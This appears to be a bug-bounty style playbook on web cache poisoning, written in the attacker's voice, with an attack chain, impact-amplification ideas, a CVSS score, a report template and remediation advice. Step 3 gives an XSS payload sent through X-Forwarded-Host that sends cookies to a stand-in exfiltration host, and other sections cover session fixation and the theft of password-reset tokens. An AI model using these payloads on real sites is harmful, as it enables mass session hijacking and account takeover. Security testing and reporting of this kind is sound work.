## Summary

Web cache poisoning turns a caching server into a weapon. You inject a malicious payload into a cached response. Every visitor who requests the poisoned resource receives your payload. One request poisons the cache. Thousands of users execute your XSS without clicking anything. The cache delivers the payload, not the origin server.

## Attacker Mindset

*"I need to find an input the origin server reflects in the response but the cache does not include in the cache key. If the cache decides whether two requests are identical based on the URL path and a couple of headers, but the origin server reads an entirely different header to build the response, I win. I send one request with my malicious header value. The cache stores that response. Every subsequent user gets my payload."*

You look for unkeyed inputs first. You probe every header, every cookie, every query parameter the origin uses but the cache ignores. Start with `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Forwarded-Proto`, `Origin`, `X-HTTP-Method-Override`, and custom debug headers. You also look at unkeyed query parameters -- `?cb=123` might be unkeyed while the rest of the URL is keyed.

You automate this. You send a request with `X-Forwarded-Host: attacker.com`. You check if the origin server reflects that value in any response field -- redirect URL, script src, form action, canonical link. If it does, you test whether the cache key ignores that header. You send the same request to a different host header value and check if the cache serves the first response.

## Impact Amplification Strategy

Single XSS is a nuisance. Cache-poisoned XSS is a pandemic. You amplify impact by:

1. **Poisoning the 404 page.** If the cache stores 404 responses and the origin reflects the request URL in the 404 page, you inject `<script>` tags directly in the path: `https://target.com/%3Cscript%3Ealert(1)%3C/script%3E`. Every 404 visitor executes XSS.

2. **Poisoning the homepage or login page.** These pages have the highest traffic volume. You target the most-visited resource to maximize victims.

3. **Poisoning static asset responses.** If the server dynamically generates JavaScript or CSS files based on host headers, you poison `app.js` or `style.css`. Every page that loads that asset executes your payload.

4. **Cookie-based poisoning.** Some apps reflect cookie values in responses. If the cache does not key on cookies, you send a poisoned cookie. All subsequent users receive your payload regardless of their own cookie state.

5. **Session fixation via cache.** You inject a known session ID into the cached login page response. Users who log in through the poisoned page inherit the session ID you control.

## Attack Chain

**Step 1: Discover unkeyed input**

```
GET /en/dashboard HTTP/1.1
Host: target.com
X-Forwarded-Host: attacker.com
```

Check the response for any reflected host value. Look at redirect URLs, `<base>` tags, `<script src="...">`, `<link href="...">`, `Canonical` headers, and `Location` headers.

**Step 2: Confirm cache key exclusion**

Send request A with the unkeyed input set to a benign value. Send request B without the input or with a different value. Request B returns the response from request A's cache entry. This confirms the cache ignores that input.

**Step 3: Inject XSS payload**

```
GET /en/dashboard HTTP/1.1
Host: target.com
X-Forwarded-Host: /"><script>fetch('https://exfil.attacker.com/?c='+document.cookie)</script>.attacker.com
```

The origin server constructs a redirect URL like:

```html
RedirectLocation: https:///"><script>...</script>.attacker.com/en/dashboard
```

Or it reflects in a `<link>` tag:

```html
<link rel="canonical" href="https:///"><script>...</script>.attacker.com/en/dashboard" />
```

**Step 4: Cache the poisoned response**

The cache stores this response. Use `X-Cache: hit` or `Age` headers to confirm caching. The cache now serves this payload to all users requesting `/en/dashboard`.

**Step 5: Harvest data**

Every visitor's cookies, CSRF tokens, and page content stream to your exfiltration endpoint.

## CVSS Vector & Score

**CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N -- 8.2 (High)**

- Network vector, low complexity, no privileges required.
- User interaction is required only in the sense that the victim visits the page.
- Scope changes because the cache infrastructure serves the payload to a different security scope (the user's browser context with the origin's permissions).
- Confidentiality impact is High (attacker reads all user data). Integrity impact is Low (attacker modifies the content but only through the injected script, not the stored data).
- Availability is Not affected.

## Chaining Opportunities

**Chain with Session Hijacking:** Poison the login page to inject a session-fixation payload. Set the user's session cookie to a known value. When the user logs in, their authenticated session uses the cookie you control. You then hijack the session by presenting the same cookie.

**Chain with Cache Deception:** First exploit a cache-deception vulnerability to cache a sensitive API response (like `https://target.com/admin/users.json/test.css`). Then use cache poisoning to modify the cached JSON response to include your data. This turns a simple cache-deception read into a persistent cache-poisoned data injection.

**Chain with Dangling Markup:** If the filter blocks `<script>` tags but allows unclosed `<img` or `<svg>` tags, inject a dangling markup payload. Exfiltrate CSRF tokens cross-origin without executing JavaScript.

**Chain with Account Takeover:** Poison a password-reset page. Inject a payload that captures the reset token from the URL and sends it to your server. Every user who clicks a password-reset link loses their account to you.

**Chain with Web Cache Poisoning + XS-Leaks:** Inject a payload that performs cross-site search attacks. Determine the existence of specific user data across origins based on cache timing or response differences.

## Report Template

**Title:** Web Cache Poisoning Leads to Persistent XSS on [PAGE]

**Severity:** High (CVSS 8.2)

**Description:** The [HEADER/COOKIE/PARAMETER] is not included in the cache key for [ENDPOINT]. The origin server reflects this value in [RESPONSE FIELD]. An attacker can inject a JavaScript payload via this input, and the caching layer serves the malicious response to all subsequent visitors.

**Steps to Reproduce:**

1. Send request to [ENDPOINT] with [HEADER]: [PAYLOAD]
2. Observe the payload reflected in [RESPONSE FIELD]
3. Send a second request without the header and receive the same cached response (verify via `Age` or `X-Cache` header)
4. The XSS payload executes in the browser of every user visiting this page

**PoC Request:**

```
[FULL HTTP REQUEST WITH PAYLOAD]
```

**Impact:** Every visitor to [ENDPOINT] executes attacker-controlled JavaScript. This leaks session cookies, CSRF tokens, and sensitive page content. Estimated user impact: [NUMBER] daily visitors.

**Remediation:** Include [HEADER/PARAMETER/COOKIE] in the cache key. Alternatively, do not reflect unkeyed inputs in the response. Use a CDN configuration that keys on all relevant inputs.

## Business Risk

A single HTTP request poisons the response for every visitor. If the target site receives 100,000 daily visitors, all 100,000 execute attacker-controlled JavaScript. This bypasses every client-side security control because the payload arrives from the same origin with the same TLS certificate. The trust relationship between the user and the site collapses.

Financial impact includes incident response costs, forensic analysis, user notification, legal liability for stolen session data, regulatory fines under GDPR or CCPA for exposed personal data, and complete loss of user trust. If the poisoned page is a login, payment page, or account dashboard, direct financial fraud follows. The cost of a single cache-poisoning incident at scale routinely exceeds $1M.
